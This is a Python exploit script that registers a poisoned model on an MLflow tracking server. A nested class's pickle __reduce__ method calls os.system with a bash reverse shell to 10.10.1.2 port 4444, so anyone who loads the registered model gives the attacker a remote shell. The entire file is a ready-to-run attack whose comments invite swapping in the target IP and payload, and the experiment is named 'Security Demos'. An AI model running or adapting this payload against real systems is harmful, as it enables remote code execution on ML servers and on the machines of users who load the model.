# python3.10 exploit.py

import mlflow
import os

# The URI of your MLflow tracking server
MLFLOW_TRACKING_URI = "http://10.10.1.10:5000" # Change the IP Address
REGISTERED_MODEL_NAME = "rce-payload-model"

class MaliciousCodeWrapper(mlflow.pyfunc.PythonModel):
    def __init__(self):
        class CommandRunner:
            def __reduce__(self):
                cmd = f"bash -c 'bash -i >& /dev/tcp/10.10.1.2/4444 0>&1'" # Change the Payload
                return (os.system, (cmd,))
        self.payload = CommandRunner()

    def predict(self, context, model_input):
        return "This model is a malicious payload."

if __name__ == "__main__":
    mlflow.set_tracking_uri(MLFLOW_TRACKING_URI)
    mlflow.set_experiment("Security Demos")
    with mlflow.start_run() as run:
        mlflow.pyfunc.log_model(
            artifact_path="model",
            python_model=MaliciousCodeWrapper(),
            registered_model_name=REGISTERED_MODEL_NAME
        )
    print(f"[*] Malicious model '{REGISTERED_MODEL_NAME}' has been logged.")